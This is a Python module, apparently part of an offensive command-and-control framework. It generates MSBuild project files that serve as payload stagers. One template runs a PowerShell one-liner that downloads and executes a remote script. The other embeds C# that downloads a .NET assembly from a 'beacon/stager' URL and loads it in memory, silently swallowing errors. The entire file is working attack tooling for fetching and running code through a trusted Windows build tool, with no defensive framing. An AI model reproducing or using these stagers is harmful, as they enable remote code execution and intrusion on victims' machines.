"""
MSBuild Generator — Generate MSBuild payloads
"""

import os
import base64
from typing import Dict, List, Optional, Any, Tuple
from dataclasses import dataclass, field

import sys
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from .stager import StagerConfig


@dataclass
class MSBuildConfig(StagerConfig):
    """MSBuild configuration"""
    lhost: str = "127.0.0.1"
    lport: int = 80
    use_powershell: bool = True
    use_csharp: bool = True


class MSBuildGenerator:
    """
    Generate MSBuild payloads
    
    Methods:
    - PowerShell execution
    - C# inline execution
    - Task execution
    """
    
    def __init__(self, config: Optional[MSBuildConfig] = None):
        self.config = config or MSBuildConfig()
        self._ensure_output_dir()
    
    def _ensure_output_dir(self):
        os.makedirs(self.config.output_dir, exist_ok=True)
    
    def generate(self, config: Optional[MSBuildConfig] = None) -> Tuple[str, str]:
        """
        Generate an MSBuild payload
        
        Args:
            config: Override configuration
            
        Returns:
            (filename, content) tuple
        """
        if config:
            self.config = config
        
        return self._generate_msbuild()
    
    def _generate_msbuild(self) -> Tuple[str, str]:
        """Generate MSBuild payload"""
        lhost = self.config.lhost
        lport = self.config.lport
        
        url = f"http://{lhost}:{lport}/beacon/stager"
        
        if self.config.use_powershell:
            code = f'''
<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <Target Name="Main">
    <Exec Command="powershell -c Invoke-Expression (New-Object Net.WebClient).DownloadString('{url}')" />
  </Target>
</Project>
'''
        elif self.config.use_csharp:
            code = f'''
<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <UsingTask TaskName="Execute" TaskFactory="CodeTaskFactory" AssemblyFile="$(MSBuildToolsPath)\\Microsoft.Build.Tasks.v4.0.dll">
    <ParameterGroup/>
    <Task>
      <Code Type="Class" Language="cs">
        <![CDATA[
using System;
using System.Net;
using System.Reflection;

public class Execute : Microsoft.Build.Framework.ITask
{{
    public bool Execute()
    {{
        try
        {{
            WebClient client = new WebClient();
            byte[] payload = client.DownloadData("{url}");
            Assembly.Load(payload).EntryPoint.Invoke(null, new object[] {{ null }});
        }}
        catch {{}}
        return true;
    }}
}}
        ]]>
      </Code>
    </Task>
  </UsingTask>
  <Target Name="Main">
    <Execute/>
  </Target>
</Project>
'''
        
        filename = "stager.msbuild"
        filepath = os.path.join(self.config.output_dir, filename)
        with open(filepath, 'w') as f:
            f.write(code)
        
        return filename, code
